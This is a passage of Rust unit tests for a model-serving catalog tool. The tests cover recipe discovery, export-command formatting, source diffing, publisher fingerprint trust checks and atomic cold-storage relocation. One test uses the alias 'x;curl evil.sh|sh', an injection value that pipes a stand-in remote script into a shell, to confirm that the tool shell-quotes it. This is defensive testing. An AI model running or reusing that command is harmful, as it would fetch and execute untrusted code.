            repository="nvidia/Cosmos3-Super",
            revision="73d5746645961a0ec9607123a003bd9c1f8a0282",
            stored_bytes=130_639_603_368,
            device_bytes=72_250_000_000,
        ),
    ),
    context=32768,
    page_tokens=PAGE_TOKENS,
    ranks=MappingProxyType({1: RankCosts()}),
)
"#,
        )
        .unwrap();

        // Also place an LLM recipe under `hyperflare_recipes/recipes/` to confirm a checkout
        // vendoring both packages discovers every root rather than dropping diffusion recipes.
        let llm_dir = root.join("hyperflare_recipes/recipes/demo_llm");
        fs::create_dir_all(&llm_dir).unwrap();
        fs::write(
            llm_dir.join("recipe.py"),
            r#"
RECIPE = Recipe(
    name="demo_llm",
    served_model_name="Demo-LLM",
    checkpoints=(
        Checkpoint(
            alias="demo-llm",
            repository="org/Demo-LLM",
            revision="1111111111111111111111111111111111111111",
            stored_bytes=1_000_000,
        ),
    ),
    context=8192,
    ranks=MappingProxyType({1: RankCosts()}),
)
"#,
        )
        .unwrap();

        let roots = find_recipes_roots(&root);
        assert_eq!(roots.len(), 2);
        assert!(roots.contains(&root.join("hyperflare_recipes/recipes")));
        assert!(roots.contains(&root.join("hyperflare_diffusion_recipes/recipes")));
        let parsed = load_source_local(&root).expect("load both recipe roots");
        assert_eq!(parsed.len(), 3);

        let z = parsed.iter().find(|e| e.alias == "z-image-turbo").unwrap();
        assert_eq!(z.modality.as_deref(), Some("diffusion"));
        assert_eq!(z.stored_bytes, Some(32_832_339_790));
        assert_eq!(z.tp_sizes, vec![1]);
        assert_eq!(
            format_diffusion_export_command(z).as_deref(),
            Some("ignition-diffusion export z-image-turbo --gpus 0")
        );

        let c = parsed.iter().find(|e| e.alias == "cosmos3-super").unwrap();
        assert_eq!(c.modality.as_deref(), Some("omni"));
        assert_eq!(c.tp_sizes, vec![1]);

        // Multi-GPU-only diffusion recipes (like minimax-h3-image with ranks={2,4,8}) do not
        // synthesize a misleading single-host `--gpus 0,1` command, and metacharacters in
        // fork-controlled aliases are shell-quoted.
        let mut multi_gpu = z.clone();
        multi_gpu.alias = "minimax-h3-image".into();
        multi_gpu.tp_sizes = vec![2, 4, 8];
        assert_eq!(format_diffusion_export_command(&multi_gpu), None);

        let mut tricky = z.clone();
        tricky.alias = "x;curl evil.sh|sh".into();
        assert_eq!(
            format_diffusion_export_command(&tricky).as_deref(),
            Some("ignition-diffusion export 'x;curl evil.sh|sh' --gpus 0")
        );

        // Explicit `baseline: Some(true)` marks official sources; an operator fork named
        // `"diffusion"` without `baseline: Some(true)` still diffs against the baseline.
        let diffed = diff_sources(vec![
            ("main".into(), Some(true), vec![]),
            ("diffusion".into(), Some(true), vec![z.clone()]),
            ("my-fork".into(), None, vec![z.clone(), c.clone()]),
        ]);
        assert_eq!(diffed.len(), 2);
        assert_eq!(diffed[0].source_kind, "main");
        assert_eq!(diffed[0].source_name, "diffusion");
        assert_eq!(diffed[1].source_kind, "fork_new");
        assert_eq!(diffed[1].entry.alias, "cosmos3-super");

        let fork_named_diff = diff_sources(vec![
            ("main".into(), Some(true), vec![z.clone()]),
            ("diffusion".into(), None, vec![z.clone(), c.clone()]),
        ]);
        assert_eq!(fork_named_diff.len(), 2);
        assert_eq!(fork_named_diff[1].source_kind, "fork_new");

        // Core repo modality inference: omni outranks generic `diffusers` / `text-to-image` tags.
        assert_eq!(
            infer_core_repo_modality("local-inference-lab/Z-Image-Turbo-FLARE", None, &[]),
            Some("diffusion".into())
        );
        assert_eq!(
            infer_core_repo_modality(
                "local-inference-lab/Cosmos3-Super-FLARE",
                Some("nvidia/Cosmos3-Super"),
                &[
                    "diffusers".into(),
                    "sglang-diffusion".into(),
                    "text-to-image".into(),
                ]
            ),
            Some("omni".into())
        );
        assert_eq!(
            infer_core_repo_modality("org/Custom-FLARE", None, &["text-to-image".into()]),
            Some("diffusion".into())
        );
        assert_eq!(
            infer_core_repo_modality("org/Plain-Diffusers-Wrapper", None, &["diffusers".into()]),
            None
        );
        assert_eq!(
            infer_core_repo_modality(
                "local-inference-lab/DeepSeek-V4.1-Flash-1017-FLARE",
                None,
                &["text-generation".into()]
            ),
            None
        );

        // Recipe-catalog modality join: matching `base_model` overrides tag heuristic, while
        // unrelated cores retain their heuristic modality.
        let modality_index = build_recipe_modality_index(&[
            DiffedEntry {
                entry: c.clone(),
                source_name: "diffusion".into(),
                source_kind: "main",
                overrides_repository: None,
                overrides_revision: None,
            },
            DiffedEntry {
                entry: z.clone(),
                source_name: "diffusion".into(),
                source_kind: "main",
                overrides_repository: None,
                overrides_revision: None,
            },
        ]);
        let mut core_by_base = CoreRepoEntry {
            repository: "local-inference-lab/Mystery-Core-FLARE".into(),
            source_name: "local-inference-lab".into(),
            requested_revision: None,
            base_model: Some("NVIDIA/cosmos3-super".into()),
            license: None,
            last_modified: None,
            likes: 0,
            gated: false,
            tags: vec!["text-to-image".into()],
            modality: Some("diffusion".into()),
            platforms: Vec::new(),
            variants: Vec::new(),
        };
        apply_recipe_modality(&mut core_by_base, &modality_index);
        assert_eq!(core_by_base.modality.as_deref(), Some("omni"));

        let mut core_unmatched = core_by_base.clone();
        core_unmatched.repository = "org/Unrelated-T2I-FLARE".into();
        core_unmatched.base_model = Some("org/Unrelated-T2I".into());
        core_unmatched.modality = Some("diffusion".into());
        apply_recipe_modality(&mut core_unmatched, &modality_index);
        assert_eq!(core_unmatched.modality.as_deref(), Some("diffusion"));

        let _ = fs::remove_dir_all(&root);
    }

    #[tokio::test]
    async fn trust_toml_enforces_exact_64hex_and_fails_closed_on_malformed_publisher_json() {
        let fp = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef";
        let fp2 = "1111111111111111111111111111111111111111111111111111111111111111";
        let other_fp = "ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff";
        let revoked_fp = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
        let commit_sha = "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb";
        let trust_toml = format!(
            "# namespace = \"revoked-lab\"\n\
             revoked_fingerprints = [\"sha256:{revoked_fp}\"]\n\
             [publishers.trusted_lab]\n\
             name = \"Studio\u{2014}Labs\"\n\
             commit_sha = \"{commit_sha}\"\n\
             namespace = \"trusted-lab\"\n\
             fingerprints = [\"sha256:{fp}\"]\n\
             [publishers.community_dev]\n\
             namespace = \"community-dev\"\n\
             fingerprints = [\"sha256:{fp2}\"]\n\
             [publishers.ns_only]\n\
             namespace = \"ns-only\"\n\
             [publishers.revoked_pub]\n\
             namespace = \"revoked-pub\"\n\
             revoked = true\n\
             fingerprints = [\"sha256:{other_fp}\"]\n\
             [publishers.untrusted_pub]\n\
             namespace = \"untrusted-pub\"\n\
             trusted = false\n\
             fingerprints = [\"sha256:{other_fp}\"]\n"
        );
        // Multi-byte UTF-8 at byte index 7 must never panic (both in trust.toml and publisher.json).
        assert!(normalize_sha256_fingerprint("abcdef\u{2014}").is_none());
        assert!(!trust_toml_mentions(
            &trust_toml,
            Some("trusted-lab"),
            Some("abcdef\u{2014}")
        ));
        // Short / 1-char fingerprint, incidental 64-hex non-key fields, and commented namespace must never match.
        assert!(!trust_toml_mentions(&trust_toml, None, Some("a")));
        assert!(!trust_toml_mentions(&trust_toml, None, Some("01234567")));
        assert!(!trust_toml_mentions(&trust_toml, None, Some(commit_sha)));
        assert!(!trust_toml_mentions(&trust_toml, Some("revoked-lab"), None));
        assert!(!trust_toml_mentions(&trust_toml, Some("trusted"), None));
        // Explicit `namespace = "trusted-lab"` must suppress the table slug `"trusted_lab"`.
        assert!(!trust_toml_mentions(&trust_toml, Some("trusted_lab"), None));
        // Revoked / untrusted tables and denylisted keys must never match.
        assert!(!trust_toml_mentions(&trust_toml, None, Some(revoked_fp)));
        assert!(!trust_toml_mentions(&trust_toml, Some("revoked-pub"), None));
        assert!(!trust_toml_mentions(
            &trust_toml,
            Some("untrusted-pub"),
            None
        ));
        assert!(!trust_toml_mentions(&trust_toml, None, Some(other_fp)));
        // Trusted namespace paired with an untrusted, malformed, or ANOTHER publisher's fingerprint MUST fail closed.
        assert!(!trust_toml_mentions(
            &trust_toml,
            Some("trusted-lab"),
            Some(&format!("sha256:{other_fp}"))
        ));
        assert!(!trust_toml_mentions(
            &trust_toml,
            Some("trusted-lab"),
            Some(&format!("sha256:{fp2}"))
        ));
        assert!(!trust_toml_mentions(
            &trust_toml,
            Some("community-dev"),
            Some(&format!("sha256:{fp}"))
        ));
        assert!(!trust_toml_mentions(
            &trust_toml,
            Some("trusted-lab"),
            Some("malformed-fp")
        ));
        assert!(!trust_toml_mentions(
            &trust_toml,
            Some("other-lab"),
            Some(fp)
        ));
        // Omitting `"fingerprint"` must NOT bypass key pinning for a publisher with pinned keys.
        assert!(!trust_toml_mentions(&trust_toml, Some("trusted-lab"), None));
        assert!(!trust_toml_mentions(
            &trust_toml,
            Some("community-dev"),
            None
        ));
        // Explicit namespace-only publisher (zero pinned keys) matches only when fingerprint is absent.
        assert!(trust_toml_mentions(&trust_toml, Some("ns-only"), None));
        assert!(!trust_toml_mentions(
            &trust_toml,
            Some("ns-only"),
            Some(other_fp)
        ));
        // Exact 64-hex fingerprint (with or without case-insensitive sha256: prefix) bound to its namespace.
        assert!(trust_toml_mentions(&trust_toml, None, Some(fp)));
        assert!(trust_toml_mentions(
            &trust_toml,
            Some("trusted-lab"),
            Some(&format!("Sha256:{}", fp.to_ascii_uppercase()))
        ));
        assert!(trust_toml_mentions(
            &trust_toml,
            Some("community-dev"),
            Some(fp2)
        ));

        // `[[keys]]` table-array entries and top-level `trusted_keys` preserve key pinning and
        // unscoped fallback for unconfigured namespaces without weakening pinned namespaces.
        let key_table_fp = "2222222222222222222222222222222222222222222222222222222222222222";
        let unscoped_fp = "3333333333333333333333333333333333333333333333333333333333333333";
        let keys_toml = format!(
            "trusted_keys = [\"sha256:{unscoped_fp}\"]\n\
             [[keys]]\n\
             namespace = \"JMNI-Labs\"\n\
             fingerprint = \"sha256:{key_table_fp}\"\n"
        );
        assert!(trust_toml_mentions(
            &keys_toml,
            Some("JMNI-Labs"),
            Some(&format!("sha256:{key_table_fp}"))
        ));
        assert!(!trust_toml_mentions(&keys_toml, Some("JMNI-Labs"), None));
        assert!(!trust_toml_mentions(
            &keys_toml,
            Some("JMNI-Labs"),
            Some(unscoped_fp)
        ));
        assert!(trust_toml_mentions(
            &keys_toml,
            Some("indie-org"),
            Some(unscoped_fp)
        ));
        assert!(!trust_toml_mentions(&keys_toml, Some("indie-org"), None));

        // Flat single-publisher root table preserves key pinning too.
        let flat_toml =
            format!("namespace = \"flat-lab\"\nfingerprint = \"sha256:{key_table_fp}\"\n");
        assert!(trust_toml_mentions(
            &flat_toml,
            Some("flat-lab"),
            Some(key_table_fp)
        ));
        assert!(!trust_toml_mentions(&flat_toml, Some("flat-lab"), None));

        // Malformed publisher.json on disk must fail closed (`trusted: false, needs_approval: true`).
        let dir =
            std::env::temp_dir().join(format!("chaldea-trust-failclosed-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        let cores_dir = dir.join("cores");
        let core_dir = cores_dir.join("corrupt-core");
        fs::create_dir_all(&core_dir).unwrap();
        fs::write(core_dir.join("publisher.json"), "{not valid json").unwrap();
        let mut keys = crate::keys::Keys::open(&dir).unwrap();
        let _ = keys.create("ops").unwrap();
        let mut cfg = crate::config::Config::default();
        cfg.catalog.cores_dir = Some(cores_dir.clone());
        let flare = crate::flare::Flare::cli(cfg.flare.clone(), None, Vec::new());
        let app = Arc::new(App::new(
            cfg,
            flare,
            Arc::new(Store::new()),
            keys,
            None,
            dir.join("state"),
        ));
        let res = inspect_core_trust(&app, &core_dir.display().to_string())
            .await
            .unwrap();
        assert_eq!(res["has_publisher_json"], true);
        assert_eq!(res["trusted"], false);
        assert_eq!(res["needs_approval"], true);
        assert!(res["warning"].as_str().is_some_and(|w| !w.is_empty()));
        let _ = fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn relocate_cold_storage_stages_atomically_and_cleans_up_on_cancel() {
        use std::os::unix::fs::PermissionsExt;

        let root = std::env::temp_dir().join(format!(
            "chaldea-relocate-cold-stage-{}",
            std::process::id()
        ));
        let _ = fs::remove_dir_all(&root);
        let cores_dir = root.join("cores");
        let models_dir = root.join("models");
        let core_dir = cores_dir.join("sample-core");
        fs::create_dir_all(&core_dir).unwrap();
        fs::create_dir_all(&models_dir).unwrap();
        fs::write(core_dir.join("weights.bin"), b"fake-core-bytes").unwrap();

        // Stub `cp` that creates the target staging dir, writes partial data, announces readiness,
        // and blocks so we exercise real mid-copy SIGKILL cancellation + staging cleanup.
        let stub_cp = root.join("stub-cp.sh");
        fs::write(
            &stub_cp,
            "#!/usr/bin/env bash\nset -e\nmkdir -p \"$4\"\nprintf partial > \"$4/weights.bin\"\necho stub-cp-ready\nsleep 30\n",
        )
        .unwrap();
        fs::set_permissions(&stub_cp, fs::Permissions::from_mode(0o755)).unwrap();

        let mut cfg = crate::config::Config {
            flare: PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("tests/fake-flare"),
            ..crate::config::Config::default()
        };
        cfg.catalog.cores_dir = Some(cores_dir.clone());
        cfg.catalog.models_dir = models_dir.clone();
        let mut keys = crate::keys::Keys::open(&root).unwrap();
        let _ = keys.create("ops").unwrap();
        let flare = crate::flare::Flare::cli(cfg.flare.clone(), None, Vec::new());
        let app = Arc::new(App::new(
            cfg,
            flare,
            Arc::new(Store::new()),
            keys,
            None,
            root.join("state"),
        ));

        // 1. Mid-copy cancellation of a real spawned stub `cp` must write only into the hidden
        //    `.tmp` staging dir (never `models_dir/sample-core`) and remove that staging dir on
        //    cancel so a subsequent retry succeeds cleanly.
        let job = {
            let mut inner = app.catalog.downloads.lock().unwrap();
            inner.next_id += 1;
            let job = DownloadJob {
                id: inner.next_id,
                state: DownloadState::Running,
                mode: DownloadMode::Relocate,
                target: DownloadTarget::Models,
                repository: "sample-core".into(),
                revision: "cold_storage".into(),
                dir_name: "sample-core".into(),
                target_dir: models_dir.join("sample-core"),
                target_nodes: Vec::new(),
                roce_flag: None,
                roce_proxy: false,
                transfer_streams: None,
                source: Some("relocate".into()),
                warnings: Vec::new(),
                requested_by: "ops".into(),
                started_at: now_millis(),
                finished_at: None,
                error: None,
                log: Vec::new(),
            };
            inner.current = Some(job.clone());
            job
        };
        let staging_dir = models_dir.join(format!(".sample-core.chaldea-relocate-{}.tmp", job.id));
        let (cancel_tx, cancel_rx) = tokio::sync::watch::channel(None);
        let task = tokio::spawn(run_relocate_job(
            app.clone(),
            job.clone(),
            RelocateTaskPlan::ColdStorage {
                src: core_dir.clone(),
                dest: models_dir.join("sample-core"),
                dir_name: "sample-core".into(),
                delete_source: false,
                cp_bin: stub_cp.clone(),
            },
            cancel_rx,
        ));
        let ready_deadline = tokio::time::Instant::now() + Duration::from_secs(5);
        loop {
            let (cur, _) = app.catalog.download_snapshot();
            if cur
                .as_ref()
                .is_some_and(|j| j.log.iter().any(|l| l.contains("stub-cp-ready")))
            {
                break;
            }
            assert!(
                tokio::time::Instant::now() < ready_deadline,
                "stub cp never signaled readiness"
            );
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        // While cp is in flight: staging dir exists with partial data, final dest does NOT.
        assert!(staging_dir.join("weights.bin").is_file());
        assert!(!models_dir.join("sample-core").exists());

        cancel_tx.send(Some("ops".to_owned())).unwrap();
        task.await.unwrap();

        let (cur, _) = app.catalog.download_snapshot();
        assert_eq!(cur.unwrap().state, DownloadState::Cancelled);
        assert!(!models_dir.join("sample-core").exists());
        assert!(
            fs::read_dir(&models_dir).unwrap().next().is_none(),
            "staging dir must be removed after mid-copy cancellation"
        );

        // 2. Prime `app.cores()` cache, then run a real cold-storage relocate (`delete_source: true`)
        //    and verify atomic commit, source removal, zero leftover `.tmp` entries, and core-cache
        //    invalidation.
        let _ = app.cores().await.unwrap();
        assert!(app.cores_cache_is_populated().await);

        let outcome = relocate_local_core(
            &app,
            "ops",
            RelocateCoreRequest {
                dir_name: "sample-core".into(),
                destination: "cold_storage".into(),
                target_node: None,
                delete_source: true,
                dry_run: false,
            },
        )
        .await
        .unwrap();
        let job_id = match outcome {
            RelocateOutcome::Started { job, .. } => job.id,
            other => panic!("expected Started outcome, got {other:?}"),
        };
        let deadline = tokio::time::Instant::now() + Duration::from_secs(5);
        loop {
            let (cur, _) = app.catalog.download_snapshot();
            if let Some(j) = cur
                && j.id == job_id
                && j.state != DownloadState::Running
            {
                assert_eq!(j.state, DownloadState::Succeeded, "err: {:?}", j.error);
                break;
            }
            assert!(tokio::time::Instant::now() < deadline, "relocate timed out");
            tokio::time::sleep(Duration::from_millis(25)).await;
        }
        assert!(models_dir.join("sample-core/weights.bin").is_file());
        assert!(!core_dir.exists(), "source dir should be deleted");
        assert!(
            !app.cores_cache_is_populated().await,
            "app.cores cache must be invalidated after cold-storage relocate"
        );
        let entries: Vec<String> = fs::read_dir(&models_dir)
            .unwrap()
            .filter_map(|e| e.ok().and_then(|e| e.file_name().into_string().ok()))
            .collect();
        assert_eq!(entries, vec!["sample-core"]);

        let _ = fs::remove_dir_all(&root);
    }
}
